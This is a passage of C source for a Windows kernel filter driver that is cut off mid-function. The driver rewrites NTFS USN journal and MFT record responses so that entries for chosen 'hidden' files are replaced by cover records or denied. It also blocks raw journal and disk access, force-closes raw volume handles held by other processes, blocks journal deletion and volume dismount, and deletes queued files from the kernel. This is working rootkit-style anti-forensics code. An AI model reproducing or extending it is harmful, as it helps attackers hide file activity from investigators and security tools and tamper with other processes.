// absolute NT path (\??\C:\... or \Device\...); ZwDeleteFile succeeds once the owning process has
// exited and closed the image section, then the slot is dropped. Entries that remain locked stay
// queued for the next pass. Runs from the rescan worker, refresh, and immediately after enqueue.
static void usn_reap_pending(void) {
    if (KeGetCurrentIrql() != PASSIVE_LEVEL) return;
    for (ULONG slot = 0; slot < USN_REAP_SLOTS; ++slot) {
        WCHAR path[USN_PATH_MAX + 1u];
        ULONG len = 0;
        ULONG gen = 0;
        KIRQL irql;
        KeAcquireSpinLock(&g_state.Lock, &irql);
        len = g_state.ReapLens[slot];
        gen = g_state.ReapGen[slot];
        if (len != 0 && len <= USN_PATH_MAX) {
            for (ULONG i = 0; i < len; ++i) path[i] = g_state.ReapPaths[slot][i];
            path[len] = L'\0';
        } else if (len != 0) {
            g_state.ReapLens[slot] = 0;
            g_state.ReapPaths[slot][0] = L'\0';
            len = 0;
        }
        KeReleaseSpinLock(&g_state.Lock, irql);
        if (len == 0) continue;
        UNICODE_STRING name;
        name.Buffer = path;
        name.Length = (USHORT)(len * sizeof(WCHAR));
        name.MaximumLength = (USHORT)((len + 1u) * sizeof(WCHAR));
        OBJECT_ATTRIBUTES oa;
        InitializeObjectAttributes(&oa, &name, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
        NTSTATUS st = ZwDeleteFile(&oa);
        if (NT_SUCCESS(st) || st == STATUS_OBJECT_NAME_NOT_FOUND || st == STATUS_OBJECT_PATH_NOT_FOUND) {
            KeAcquireSpinLock(&g_state.Lock, &irql);
            if (g_state.ReapLens[slot] == len && g_state.ReapGen[slot] == gen) {
                g_state.ReapLens[slot] = 0;
                g_state.ReapPaths[slot][0] = L'\0';
            }
            KeReleaseSpinLock(&g_state.Lock, irql);
        }
    }
}

#if USN_AUTO_RESCAN_MS > 0
static VOID UsnRescanWork(PDEVICE_OBJECT DeviceObject, PVOID Context) {
    UNREFERENCED_PARAMETER(DeviceObject);
    UNREFERENCED_PARAMETER(Context);
    if (g_unloading == 0) {
        usn_rescan_volumes(g_driver_object);
        if (InterlockedExchange(&g_sweep_pending, 0) != 0) usn_sweep_raw_handles();
        usn_reap_pending();
        if (g_unloading == 0) {
            LARGE_INTEGER due;
            due.QuadPart = -((LONGLONG)USN_AUTO_RESCAN_MS * 10000LL);
            KeSetTimer(&g_rescan_timer, due, &g_rescan_dpc);
            // Closes the race with unload: if unload already canceled the timer before this arm,
            // the re-check sees g_unloading and cancels the just-armed timer itself.
            if (g_unloading != 0) KeCancelTimer(&g_rescan_timer);
        }
    }
    InterlockedExchange(&g_rescan_busy, 0);
    KeSetEvent(&g_rescan_done, IO_NO_INCREMENT, FALSE);
}

static VOID UsnRescanDpc(PKDPC Dpc, PVOID Context, PVOID SystemArgument1, PVOID SystemArgument2) {
    UNREFERENCED_PARAMETER(Dpc);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(SystemArgument1);
    UNREFERENCED_PARAMETER(SystemArgument2);
    if (g_unloading != 0) return;
    if (InterlockedIncrement(&g_rescan_busy) == 1) {
        IoQueueWorkItem(g_rescan_work, UsnRescanWork, DelayedWorkQueue, NULL);
    } else {
        InterlockedDecrement(&g_rescan_busy);
    }
}

static void usn_start_rescan(void) {
    g_rescan_work = IoAllocateWorkItem(g_state.CtlDevice);
    if (g_rescan_work == NULL) return;
    KeInitializeTimerEx(&g_rescan_timer, SynchronizationTimer);
    KeInitializeDpc(&g_rescan_dpc, UsnRescanDpc, NULL);
    KeInitializeEvent(&g_rescan_done, NotificationEvent, FALSE);
    g_unloading = 0;
    g_rescan_busy = 0;
    LARGE_INTEGER due;
    due.QuadPart = -((LONGLONG)USN_AUTO_RESCAN_MS * 10000LL);
    KeSetTimer(&g_rescan_timer, due, &g_rescan_dpc);
}

static void usn_stop_rescan(void) {
    if (g_rescan_work == NULL) return;
    InterlockedExchange(&g_unloading, 1);
    KeCancelTimer(&g_rescan_timer);
    KeFlushQueuedDpcs();
    while (InterlockedCompareExchange(&g_rescan_busy, 0, 0) != 0) {
        KeWaitForSingleObject(&g_rescan_done, Executive, KernelMode, FALSE, NULL);
    }
    IoFreeWorkItem(g_rescan_work);
    g_rescan_work = NULL;
}
#endif

// ---------------------------------------------------------------------------------------------
// Filter dispatch

static NTSTATUS UsnPassThrough(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    if (DeviceObject == g_state.CtlDevice) {
        Irp->IoStatus.Status = STATUS_INVALID_DEVICE_REQUEST;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INVALID_DEVICE_REQUEST;
    }
    PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)DeviceObject->DeviceExtension;
    if (ext == NULL || ext->Magic != USN_FILTER_MAGIC || ext->LowerDevice == NULL) {
        Irp->IoStatus.Status = STATUS_INVALID_DEVICE_STATE;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INVALID_DEVICE_STATE;
    }
    IoSkipCurrentIrpStackLocation(Irp);
    return IoCallDriver(ext->LowerDevice, Irp);
}

static int usn_is_target_fsctl(ULONG ctl) {
    if (ctl == FSCTL_READ_USN_JOURNAL) return 1;
#if USN_FILTER_UNPRIV_JOURNAL
    if (ctl == FSCTL_READ_UNPRIVILEGED_USN_JOURNAL) return 1;
#endif
#if USN_FILTER_ENUM
    if (ctl == FSCTL_ENUM_USN_DATA) return 1;
#endif
#if USN_FILTER_FILE_USN_DATA
    if (ctl == FSCTL_READ_FILE_USN_DATA) return 1;
#endif
#if USN_FILTER_MFT_RECORD
    if (ctl == FSCTL_GET_NTFS_FILE_RECORD) return 1;
#endif
    return 0;
}

// True when the FILE_OBJECT names the raw NTFS USN stream ($Extend\$UsnJrnl:$J), including opens
// relative to a parent handle (RelatedFileObject chain) and ADS-typed forms (:$J:$DATA).
// The parent chain is flattened into a bounded uppercase tail window; only fixed ASCII metadata
// names matter, so no locale tables are needed.
static int usn_is_raw_journal_stream(PFILE_OBJECT fo) {
    if (fo == NULL) return 0;
    PFILE_OBJECT chain[8];
    int n = 0;
    for (PFILE_OBJECT cur = fo; cur != NULL && n < 8; cur = cur->RelatedFileObject) chain[n++] = cur;

    WCHAR buf[384];
    ULONG len = 0;
    for (int i = n - 1; i >= 0; --i) {
        UNICODE_STRING* nm = &chain[i]->FileName;
        if (nm->Buffer == NULL || nm->Length == 0) continue;
        ULONG chars = (ULONG)(nm->Length / sizeof(WCHAR));
        if (len > 0) {
            WCHAR first = nm->Buffer[0];
            WCHAR prev = buf[len - 1];
            if (prev != L'\\' && prev != L':' && first != L'\\' && first != L':') {
                if (len + 1 >= (ULONG)(sizeof(buf) / sizeof(buf[0]))) {
                    ULONG drop = len / 2;
                    memmove(buf, buf + drop, (len - drop) * sizeof(WCHAR));
                    len -= drop;
                }
                buf[len++] = L'\\';
            }
        }
        for (ULONG k = 0; k < chars; ++k) {
            WCHAR c = nm->Buffer[k];
            if (c >= L'a' && c <= L'z') c = (WCHAR)(c - 0x20);
            if (len + 1 >= (ULONG)(sizeof(buf) / sizeof(buf[0]))) {
                ULONG drop = len / 2;
                memmove(buf, buf + drop, (len - drop) * sizeof(WCHAR));
                len -= drop;
            }
            buf[len++] = c;
        }
    }

    static const WCHAR needle[] = L"$USNJRNL:$J";
    const ULONG nlen = 11u;
    if (len < nlen) return 0;
    for (ULONG i = 0; i + nlen <= len; ++i) {
        ULONG j = 0;
        while (j < nlen && buf[i + j] == needle[j]) ++j;
        if (j == nlen) {
            if (i + nlen == len) return 1;
            WCHAR t = buf[i + nlen];
            if (t == L':' || t == L'\\' || t == L'$') return 1;
        }
    }
    return 0;
}

// True for a user-mode file object that represents raw volume/disk access or the raw USN stream.
// Used only by the attach-time handle sweep, which force-closes such handles opened before the
// filter was attached so they cannot bypass the create/read/FSCTL interception points.
static int usn_handle_is_raw_target(PFILE_OBJECT fo) {
    if (fo == NULL) return 0;
    if (usn_is_raw_journal_stream(fo)) return 1;
    if (fo->FileName.Length == 0 && fo->RelatedFileObject == NULL && fo->DeviceObject != NULL) {
        ULONG t = fo->DeviceObject->DeviceType;
        if (t == FILE_DEVICE_DISK || t == FILE_DEVICE_DISK_FILE_SYSTEM ||
            t == FILE_DEVICE_CD_ROM || t == FILE_DEVICE_CD_ROM_FILE_SYSTEM ||
            t == FILE_DEVICE_TAPE || t == FILE_DEVICE_TAPE_FILE_SYSTEM) {
            return 1;
        }
    }
    return 0;
}

// Enumerates the system handle table and closes pre-existing user-mode raw volume/disk/$J
// handles. Runs at PASSIVE_LEVEL after new filter devices attach (DriverEntry, PnP notification,
// rescan work item, refresh IOCTL). Kernel-mode handles and ordinary file handles are untouched.
// The handle is duplicated for inspection first; only a verified raw target is closed in the
// owning process. Returns 1 when the sweep ran, 0 when called at raised IRQL or already busy.
static int usn_sweep_raw_handles(void) {
#if USN_SWEEP_HANDLES
    if (KeGetCurrentIrql() != PASSIVE_LEVEL) return 0;
    if (InterlockedCompareExchange(&g_sweep_busy, 1, 0) != 0) return 0;
    InterlockedIncrement64(&g_state.HandleSweeps);

    // Open a probe handle in the caller's handle table before snapshotting. ntdll.dll is the
    // primary probe because the control device name is removed at FINALIZE; the control path
    // stays as a fallback before seal. No OBJ_KERNEL_HANDLE: the handle has to show up under the
    // current process in SystemHandleInformation so its FILE_OBJECT type index can be read.
    HANDLE probe = NULL;
    const WCHAR* probe_paths[2] = { L"\\SystemRoot\\System32\\ntdll.dll", USN_DEVICE_NAME };
    for (int p = 0; p < 2 && probe == NULL; ++p) {
        UNICODE_STRING probe_name;
        RtlInitUnicodeString(&probe_name, probe_paths[p]);
        OBJECT_ATTRIBUTES probe_oa;
        InitializeObjectAttributes(&probe_oa, &probe_name, OBJ_CASE_INSENSITIVE, NULL, NULL);
        IO_STATUS_BLOCK probe_iosb;
        memset(&probe_iosb, 0, sizeof(probe_iosb));
        NTSTATUS pst = ZwOpenFile(&probe, FILE_READ_ATTRIBUTES | SYNCHRONIZE, &probe_oa, &probe_iosb,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                  FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT);
        if (!NT_SUCCESS(pst)) probe = NULL;
    }
    if (probe == NULL) goto sweep_done;

    USN_SYSTEM_HANDLE_INFO* info = NULL;
    ULONG needed = 0;
    NTSTATUS qs = ZwQuerySystemInformation(64u, NULL, 0, &needed);
    UNREFERENCED_PARAMETER(qs);
    if (needed == 0) needed = 1u << 20;
    for (int attempt = 0; attempt < 4 && info == NULL; ++attempt) {
        ULONG size = needed + 0x10000u;
        if (size < needed) break;
        info = (USN_SYSTEM_HANDLE_INFO*)ExAllocatePool2(POOL_FLAG_PAGED, size, (ULONG)USN_POOL_TAG);
        if (info == NULL) break;
        ULONG ret = 0;
        NTSTATUS st = ZwQuerySystemInformation(64u, info, size, &ret);
        if (st == STATUS_INFO_LENGTH_MISMATCH) {
            ExFreePoolWithTag(info, (ULONG)USN_POOL_TAG);
            info = NULL;
            needed = ret + 0x10000u;
            continue;
        }
        if (!NT_SUCCESS(st)) {
            ExFreePoolWithTag(info, (ULONG)USN_POOL_TAG);
            info = NULL;
            break;
        }
    }
    if (info == NULL) {
        ZwClose(probe);
        goto sweep_done;
    }

    USHORT file_type_index = 0;
    {
        ULONG_PTR probe_pid = (ULONG_PTR)PsGetCurrentProcessId();
        ULONG_PTR probe_count = info->NumberOfHandles;
        for (ULONG_PTR i = 0; i < probe_count; ++i) {
            if (info->Handles[i].UniqueProcessId == probe_pid &&
                info->Handles[i].HandleValue == (ULONG_PTR)probe) {
                file_type_index = info->Handles[i].ObjectTypeIndex;
                break;
            }
        }
    }
    ZwClose(probe);
    if (file_type_index == 0) {
        ExFreePoolWithTag(info, (ULONG)USN_POOL_TAG);
        goto sweep_done;
    }

    ULONG_PTR self_pid = (ULONG_PTR)PsGetCurrentProcessId();
    ULONG_PTR cached_pid = 0;
    HANDLE cached_proc = NULL;
    ULONG_PTR count = info->NumberOfHandles;
    for (ULONG_PTR i = 0; i < count; ++i) {
        USN_SYSTEM_HANDLE_ENTRY* e = &info->Handles[i];
        if (e->ObjectTypeIndex != file_type_index) continue;
        ULONG_PTR pid = e->UniqueProcessId;
        if (pid == 0 || pid == 4 || pid == self_pid) continue;
        if (pid != cached_pid) {
            if (cached_proc != NULL) ZwClose(cached_proc);
            cached_proc = NULL;
            cached_pid = 0;
            CLIENT_ID cid;
            cid.UniqueProcess = (HANDLE)pid;
            cid.UniqueThread = NULL;
            OBJECT_ATTRIBUTES proc_oa;
            InitializeObjectAttributes(&proc_oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
            if (NT_SUCCESS(ZwOpenProcess(&cached_proc, PROCESS_DUP_HANDLE, &proc_oa, &cid))) {
                cached_pid = pid;
            }
        }
        if (cached_proc == NULL) continue;

        HANDLE dup = NULL;
        if (!NT_SUCCESS(ZwDuplicateObject(cached_proc, (HANDLE)e->HandleValue,
                                          NtCurrentProcess(), &dup, 0, 0, DUPLICATE_SAME_ACCESS)) ||
            dup == NULL) {
            continue;
        }
        PFILE_OBJECT fo = NULL;
        if (NT_SUCCESS(ObReferenceObjectByHandle(dup, 0, *IoFileObjectType, KernelMode,
                                                  (PVOID*)&fo, NULL)) && fo != NULL) {
            int should_close = usn_handle_is_raw_target(fo);
            ObDereferenceObject(fo);
            if (should_close) {
                HANDLE closed_dup = NULL;
                if (NT_SUCCESS(ZwDuplicateObject(cached_proc, (HANDLE)e->HandleValue,
                                                  NtCurrentProcess(), &closed_dup, 0, 0,
                                                  DUPLICATE_CLOSE_SOURCE | DUPLICATE_SAME_ACCESS))) {
                    if (closed_dup != NULL) ZwClose(closed_dup);
                    InterlockedIncrement64(&g_state.HandlesClosed);
                }
            }
        }
        ZwClose(dup);
    }
    if (cached_proc != NULL) ZwClose(cached_proc);
    ExFreePoolWithTag(info, (ULONG)USN_POOL_TAG);
sweep_done:
    InterlockedExchange(&g_sweep_busy, 0);
    return 1;
#else
    return 0;
#endif
}

// IRP_MJ_CREATE on a filtered device:
//  - volume filter: deny user-mode opens of the raw $UsnJrnl:$J stream. Raw volume handles
//    (\\.\C:) stay openable because journal readers issue FSCTL_QUERY/READ_USN_JOURNAL on them;
//    raw sector I/O on those handles is denied separately in UsnRawIo. Ordinary file/directory
//    opens pass through.
//  - raw disk filter: deny every user-mode open (PhysicalDriveN / raw disk handles).
static NTSTATUS UsnFsCreate(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)DeviceObject->DeviceExtension;
    if (ext == NULL || ext->Magic != USN_FILTER_MAGIC || ext->LowerDevice == NULL) {
        Irp->IoStatus.Status = STATUS_INVALID_DEVICE_STATE;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INVALID_DEVICE_STATE;
    }
    if (g_state.FilterEnabled != 0 && Irp->RequestorMode == UserMode) {
        PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(Irp);
        PFILE_OBJECT fo = sp->FileObject;
        int deny = 0;
#if USN_LOCK_RAW_DISK
        if (ext->Kind == USN_FILTER_KIND_RAW_DISK) {
            InterlockedIncrement64(&g_state.RawDiskBlocked);
            deny = 1;
        }
#endif
#if USN_LOCK_RAW_JOURNAL
        if (!deny && ext->Kind == USN_FILTER_KIND_VOLUME && fo != NULL &&
            usn_is_raw_journal_stream(fo)) {
            InterlockedIncrement64(&g_state.RawJournalBlocked);
            deny = 1;
        }
#endif
        (void)fo;
        if (deny) {
            Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
            Irp->IoStatus.Information = 0;
            IoCompleteRequest(Irp, IO_NO_INCREMENT);
            return STATUS_ACCESS_DENIED;
        }
    }
    IoSkipCurrentIrpStackLocation(Irp);
    return IoCallDriver(ext->LowerDevice, Irp);
}

static void usn_zero_tail(PUCHAR buf, ULONG from, ULONG to) {
    if (buf == NULL || from >= to) return;
    memset(buf + from, 0, (size_t)(to - from));
}

// Shared in-place scrub completion for the METHOD_NEITHER USN FSCTLs. The lower file system has
// already written `Information` bytes into the locked buffer; every dropped parseable record is
// overwritten at the same offset by a same-length cover record, headers are left untouched, and
// any bytes past Information are zeroed so stale data never rides along.
// Fail-closed rules:
//  - unparseable/unknown framed records or a framing error: journal/enum responses shrink to the
//    untouched 8-byte header with the tail zeroed (caller advances via the real NextUsn/NextFrn and
//    no record bytes leak); cover bytes written before the error are discarded.
//  - FSCTL_READ_FILE_USN_DATA is the single-file query: the caller's handle pins the real FRN, so a
//    substituted record would be inconsistent with the file. Hidden, skipped, malformed, or empty
//    records answer with STATUS_JOURNAL_ENTRY_DELETED and a zeroed buffer instead.
static NTSTATUS UsnFsControlComplete(PDEVICE_OBJECT DeviceObject, PIRP Irp, PVOID Context) {
    UNREFERENCED_PARAMETER(DeviceObject);
    PUSN_SCRUB_CTX ctx = (PUSN_SCRUB_CTX)Context;

    if (Irp->PendingReturned) IoMarkIrpPending(Irp);

    NTSTATUS status = Irp->IoStatus.Status;
    ULONG_PTR info = Irp->IoStatus.Information;
    int have_data = (NT_SUCCESS(status) || status == STATUS_BUFFER_OVERFLOW);
    if (have_data && ctx->Mdl != NULL) {
        ULONG orig_len = (info > (ULONG_PTR)ctx->OutLength) ? ctx->OutLength : (ULONG)info;
        PVOID sys = MmGetSystemAddressForMdlSafe(ctx->Mdl, NormalPagePriority | MdlMappingNoExecute);
        if (sys == NULL) {
            // Fail closed: never hand back an unscanned buffer if the MDL cannot be mapped.
            Irp->IoStatus.Status = STATUS_INSUFFICIENT_RESOURCES;
            Irp->IoStatus.Information = 0;
        } else {
            usn_u8* buf = (usn_u8*)sys;
            usn_u32 scanned = 0, dropped = 0, skipped = 0, covers = 0;
            int file_deleted = 0;
            int fail_closed = 0;

            if (orig_len > ctx->HeaderLen) {
                usn_u32 tmpl_count = (usn_u32)InterlockedCompareExchange(&g_cover_template_count, 0, 0);
                const usn_cover_template* tmpl = (tmpl_count != 0) ? g_cover_templates : NULL;
                usn_scrub_result r = usn_scrub_records_inplace(buf, orig_len, ctx->HeaderLen,
                                                               usn_should_drop, &g_state, tmpl, tmpl_count);
                scanned = r.records_seen;
                dropped = r.records_dropped;
                skipped = r.records_skipped;
                covers = r.cover_bytes;
                if (ctx->Kind == USN_SCRUB_KIND_FILE_USN &&
                    (r.records_dropped != 0 || r.records_skipped != 0 || r.framing_error != 0 ||
                     r.records_seen == 0)) {
                    file_deleted = 1;
                    covers = 0;
                } else if (ctx->Kind != USN_SCRUB_KIND_FILE_USN &&
                           (r.records_skipped != 0 || r.framing_error != 0)) {
                    fail_closed = 1;
                    covers = 0;
                }
            }

            if (file_deleted) {
                usn_zero_tail(buf, 0, ctx->OutLength);
                Irp->IoStatus.Status = STATUS_JOURNAL_ENTRY_DELETED;
                Irp->IoStatus.Information = 0;
            } else if (fail_closed && ctx->HeaderLen > 0) {
                // Header (real NextUsn / NextFrn) survives; every record byte is discarded.
                usn_zero_tail(buf, ctx->HeaderLen, ctx->OutLength);
                Irp->IoStatus.Information = (ULONG_PTR)ctx->HeaderLen;
            } else {
                if (orig_len < ctx->OutLength) usn_zero_tail(buf, orig_len, ctx->OutLength);
                Irp->IoStatus.Information = (ULONG_PTR)orig_len;
            }

            if (scanned != 0) {
                KIRQL irql;
                KeAcquireSpinLock(&g_state.Lock, &irql);
                g_state.RecordsSeen += scanned;
                g_state.RecordsDropped += dropped;
                KeReleaseSpinLock(&g_state.Lock, irql);
            }
            if (skipped != 0) InterlockedAdd64(&g_state.RecordsSkipped, (LONG64)skipped);
            if (covers != 0) InterlockedAdd64(&g_state.CoverBytesWritten, (LONG64)covers);
            if (ctx->Kind == USN_SCRUB_KIND_UNPRIV)
                InterlockedIncrement64(&g_state.UnprivReadsFiltered);
            else if (ctx->Kind == USN_SCRUB_KIND_FILE_USN)
                InterlockedIncrement64(&g_state.FileUsnReadsFiltered);
        }
        InterlockedIncrement64((volatile LONG64*)&g_state.BuffersScanned);
    }

    if (ctx->Mdl != NULL) {
        MmUnlockPages(ctx->Mdl);
        IoFreeMdl(ctx->Mdl);
    }
    ExFreePoolWithTag(ctx, (ULONG)USN_POOL_TAG);
    return STATUS_SUCCESS;
}

// Locks the caller's output buffer for the life of the IRP. MmProbeAndLockPages can raise on a
// raced/invalid user address; the SEH frame converts that into the IRP status (fail closed). No
// input buffer is read or patched: in-place substitution keeps NTFS-issued cursors intact.
static NTSTATUS UsnFilterFsControl(PUSN_FILTER_EXT ext, PIRP Irp, ULONG out_len, PVOID out_buf,
                                   ULONG header_len, ULONG kind) {
    PUSN_SCRUB_CTX ctx = (PUSN_SCRUB_CTX)ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(USN_SCRUB_CTX),
                                                         (ULONG)USN_POOL_TAG);
    if (ctx == NULL) {
        Irp->IoStatus.Status = STATUS_INSUFFICIENT_RESOURCES;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    memset(ctx, 0, sizeof(*ctx));
    ctx->OutLength = out_len;
    ctx->HeaderLen = header_len;
    ctx->Kind = kind;

    PMDL mdl = NULL;
    NTSTATUS ex_status = STATUS_SUCCESS;
    __try {
        mdl = IoAllocateMdl(out_buf, out_len, FALSE, FALSE, NULL);
        if (mdl == NULL) {
            ex_status = STATUS_INSUFFICIENT_RESOURCES;
        } else {
            MmProbeAndLockPages(mdl, Irp->RequestorMode, IoModifyAccess);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        ex_status = GetExceptionCode();
    }

    if (!NT_SUCCESS(ex_status) || mdl == NULL) {
        if (mdl != NULL) IoFreeMdl(mdl);
        ExFreePoolWithTag(ctx, (ULONG)USN_POOL_TAG);
        if (NT_SUCCESS(ex_status)) ex_status = STATUS_INSUFFICIENT_RESOURCES;
        Irp->IoStatus.Status = ex_status;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return ex_status;
    }

    ctx->Mdl = mdl;
    IoCopyCurrentIrpStackLocationToNext(Irp);
    IoSetCompletionRoutine(Irp, UsnFsControlComplete, ctx, TRUE, TRUE, TRUE);
    return IoCallDriver(ext->LowerDevice, Irp);
}

// FSCTL_GET_NTFS_FILE_RECORD (METHOD_BUFFERED): input is the target FRN, output is
// { FRN, FileRecordLength, raw FILE record }. Direct FRN hits are denied before reaching NTFS;
// otherwise the response is scanned post-completion (on a scratch copy, so fixups never alter a
// legitimate record) for resident $FILE_NAME attributes matching the hidden predicate. A match,
// a truncated/overflowed response, or a response that cannot be verified zeroes the buffer and
// fails the IRP (STATUS_ACCESS_DENIED; resource failure uses STATUS_INSUFFICIENT_RESOURCES).
static NTSTATUS UsnMftComplete(PDEVICE_OBJECT DeviceObject, PIRP Irp, PVOID Context) {
    UNREFERENCED_PARAMETER(DeviceObject);
    PUSN_MFT_CTX ctx = (PUSN_MFT_CTX)Context;
    if (Irp->PendingReturned) IoMarkIrpPending(Irp);

    NTSTATUS status = Irp->IoStatus.Status;
    ULONG_PTR info = Irp->IoStatus.Information;
    if ((NT_SUCCESS(status) || status == STATUS_BUFFER_OVERFLOW) && ctx->SystemBuffer != NULL) {
        usn_u8* out = (usn_u8*)ctx->SystemBuffer;
        ULONG out_cap = ctx->OutputLength;
        int deny = 0;
        NTSTATUS deny_status = STATUS_ACCESS_DENIED;
        if (status == STATUS_BUFFER_OVERFLOW || out_cap < 12u) {
            deny = 1; // cannot verify a truncated response: fail closed rather than leak bytes
        } else {
            ULONG max_out = (info > (ULONG_PTR)out_cap) ? out_cap : (ULONG)info;
            u64 frn = usn_rd64(out);
            usn_u32 rec_len = usn_rd32(out + 8u);
            if (max_out < 12u || rec_len < 48u || max_out - 12u < rec_len) {
                deny = 1;
            } else {
                int hidden = usn_frn_is_hidden_direct(frn);
                if (hidden == 0) {
                    usn_u8* scratch = (usn_u8*)ExAllocatePool2(POOL_FLAG_NON_PAGED, rec_len,
                                                               (ULONG)USN_POOL_TAG);
                    if (scratch == NULL) {
                        deny = 1;
                        deny_status = STATUS_INSUFFICIENT_RESOURCES;
                    } else {
                        memcpy(scratch, out + 12u, rec_len);
                        int valid = 0, attr_list = 0;
                        hidden = usn_mft_record_scan_ex(scratch, rec_len, frn, usn_mft_match,
                                                        &g_state, &valid, &attr_list);
                        ExFreePoolWithTag(scratch, (ULONG)USN_POOL_TAG);
                        // Fail closed when the FILE record cannot be verified, or when an
                        // $ATTRIBUTE_LIST means $FILE_NAME may live in extension records that
                        // this buffer does not carry.
                        if (!valid || attr_list) deny = 1;
                    }
                }
                if (hidden) deny = 1;
            }
        }
        if (deny) {
            memset(out, 0, (size_t)out_cap);
            Irp->IoStatus.Status = deny_status;
            Irp->IoStatus.Information = 0;
            if (deny_status == STATUS_ACCESS_DENIED) InterlockedIncrement64(&g_state.MftRecordsBlocked);
        }
    }
    ExFreePoolWithTag(ctx, (ULONG)USN_POOL_TAG);
    return STATUS_SUCCESS;
}

static NTSTATUS UsnFilterMftRecord(PUSN_FILTER_EXT ext, PIRP Irp) {
    // USN_POLICY_HIDE_ALL closes the raw MFT record surface unconditionally: every
    // FSCTL_GET_NTFS_FILE_RECORD read is denied before reaching NTFS.
    if ((InterlockedCompareExchange(&g_state.PolicyFlags, 0, 0) & USN_POLICY_HIDE_ALL) != 0) {
        InterlockedIncrement64(&g_state.MftRecordsBlocked);
        Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_ACCESS_DENIED;
    }
    PVOID sb = Irp->AssociatedIrp.SystemBuffer;
    u64 frn = usn_rd64((const usn_u8*)sb);
    if (usn_frn_is_hidden_direct(frn)) {
        InterlockedIncrement64(&g_state.MftRecordsBlocked);
        Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_ACCESS_DENIED;
    }

    PUSN_MFT_CTX ctx = (PUSN_MFT_CTX)ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(USN_MFT_CTX),
                                                     (ULONG)USN_POOL_TAG);
    if (ctx == NULL) {
        Irp->IoStatus.Status = STATUS_INSUFFICIENT_RESOURCES;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    ctx->SystemBuffer = sb;
    ctx->OutputLength = IoGetCurrentIrpStackLocation(Irp)->Parameters.FileSystemControl.OutputBufferLength;
    IoCopyCurrentIrpStackLocationToNext(Irp);
    IoSetCompletionRoutine(Irp, UsnMftComplete, ctx, TRUE, TRUE, TRUE);
    return IoCallDriver(ext->LowerDevice, Irp);
}

static NTSTATUS UsnFsControl(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)DeviceObject->DeviceExtension;
    if (ext == NULL || ext->Magic != USN_FILTER_MAGIC || ext->LowerDevice == NULL) {
        Irp->IoStatus.Status = STATUS_INVALID_DEVICE_STATE;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INVALID_DEVICE_STATE;
    }

    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(Irp);
    ULONG ctl = sp->Parameters.FileSystemControl.FsControlCode;
#if USN_LOCK_VOLUME_ADMIN
    if (g_state.FilterEnabled != 0 && Irp->RequestorMode == UserMode &&
        (ctl == FSCTL_LOCK_VOLUME || ctl == FSCTL_UNLOCK_VOLUME ||
         ctl == FSCTL_DISMOUNT_VOLUME || ctl == FSCTL_DELETE_USN_JOURNAL)) {
        InterlockedIncrement64(&g_state.VolumeAdminBlocked);
        Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_ACCESS_DENIED;
    }
#endif
    int filtering_needed = usn_is_target_fsctl(ctl) &&
        g_state.FilterEnabled != 0 &&
        (g_state.FrnTableUsed != 0 || g_state.NameTableUsed != 0 ||
         g_state.SubstrUsed != 0 ||
         (g_state.PolicyFlags & USN_POLICY_KNOWN_MASK) != 0);
    if (filtering_needed && KeGetCurrentIrql() == PASSIVE_LEVEL) {
        ULONG out_len = sp->Parameters.FileSystemControl.OutputBufferLength;
#if USN_FILTER_MFT_RECORD
        if (ctl == FSCTL_GET_NTFS_FILE_RECORD) {
            ULONG in_len = sp->Parameters.FileSystemControl.InputBufferLength;
            if (Irp->AssociatedIrp.SystemBuffer != NULL && in_len >= 8u && out_len >= 12u) {
                return UsnFilterMftRecord(ext, Irp);
            }
        } else
#endif
        {
            PVOID out_buf = Irp->UserBuffer;
            int is_file_usn = (ctl == FSCTL_READ_FILE_USN_DATA);
            ULONG header_len = is_file_usn ? 0u : 8u;
            ULONG min_len = is_file_usn ? 1u : (header_len + 60u);
            if (out_buf != NULL && out_len >= min_len) {
                ULONG kind = USN_SCRUB_KIND_READ;
                if (ctl == FSCTL_READ_UNPRIVILEGED_USN_JOURNAL) kind = USN_SCRUB_KIND_UNPRIV;
                else if (ctl == FSCTL_ENUM_USN_DATA) kind = USN_SCRUB_KIND_ENUM;
                else if (is_file_usn) kind = USN_SCRUB_KIND_FILE_USN;
                return UsnFilterFsControl(ext, Irp, out_len, out_buf, header_len, kind);
            }
        }
    }

    IoSkipCurrentIrpStackLocation(Irp);
